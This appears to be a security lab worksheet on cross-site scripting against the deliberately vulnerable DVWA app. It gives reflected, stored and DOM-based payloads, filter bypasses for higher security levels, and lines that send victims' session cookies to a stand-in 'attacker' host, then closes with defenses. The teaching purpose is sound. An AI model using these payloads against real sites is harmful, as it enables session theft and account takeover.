# Experiment 24 — Cross-Site Scripting (XSS) on DVWA

Prerequisite: DVWA running ([exp22_dvwa.md](exp22_dvwa.md)), Security = **Low**.

## A. Reflected XSS
Page: `http://127.0.0.1/dvwa/vulnerabilities/xss_r/`

Form parameter: `name=`. The page echoes `Hello, $name`.

### Payloads (Low)
```
<script>alert('XSS')</script>
<svg/onload=alert(1)>
<img src=x onerror=alert(document.cookie)>
"><script>alert(1)</script>
```

### Crafted URL (delivered via email/IM)
```
http://127.0.0.1/dvwa/vulnerabilities/xss_r/?name=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E
```

### Cookie exfiltration
On the attacker host start a listener:
```bash
python3 -m http.server 8888
```
Send a victim this URL:
```
http://target/dvwa/vulnerabilities/xss_r/?name=<script>fetch('http://attacker:8888/?c='+document.cookie)</script>
```
The HTTP server log shows the victim's `PHPSESSID` and `security` cookies.

## B. Stored XSS
Page: `http://127.0.0.1/dvwa/vulnerabilities/xss_s/`

Submit a guestbook entry. In the *Message* field paste:
```
<script>alert('Stored XSS - all visitors fire this')</script>
```
(The *Name* field has a 10-char limit in HTML, easily bypassed by editing the form with DevTools or curl.)

Now every visitor — including admin — triggers the script.

### Account takeover demo
1. Attacker stores: `<script>fetch('http://attacker:8888/?c='+document.cookie)</script>`.
2. Admin visits the page; their cookie is sent to the attacker.
3. Attacker imports the cookie into their browser → logged in as admin.

## C. DOM-based XSS
Page: `http://127.0.0.1/dvwa/vulnerabilities/xss_d/`

The page reads `document.location` and writes the language into the DOM
without sanitization. Inject via the URL fragment:
```
http://target/dvwa/vulnerabilities/xss_d/?default=English#<script>alert(1)</script>
```
(Some payloads require closing the `<option>` tag first: `</option></select><script>alert(1)</script>`.)

## D. Compare with higher security levels

**Medium** strips `<script>` with `str_replace`, but case-variant or
nested tags bypass it:
```
<ScRiPt>alert(1)</ScRiPt>
<scr<script>ipt>alert(1)</scr</script>ipt>
<svg/onload=alert(1)>
```

**High** uses a regex that strips all `<script>` variants — bypass via
non-`<script>` event handlers:
```
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
<body onload=alert(1)>
```

**Impossible** uses `htmlspecialchars($name, ENT_QUOTES, 'UTF-8', false)`
on output, which is the correct fix.

## Defenses to discuss
- **Output encoding** matched to the context (HTML body, attribute, JS, URL).
- Auto-escaping templates: Twig, Jinja2 with `autoescape=True`, React JSX.
- **Content-Security-Policy** header (e.g. `default-src 'self'; script-src 'self' 'nonce-…';`).
- Input validation as a *secondary* layer — never the primary fix.
- HttpOnly + Secure + SameSite cookies make session theft via XSS harder.
- Subresource Integrity (SRI) for any third-party scripts.
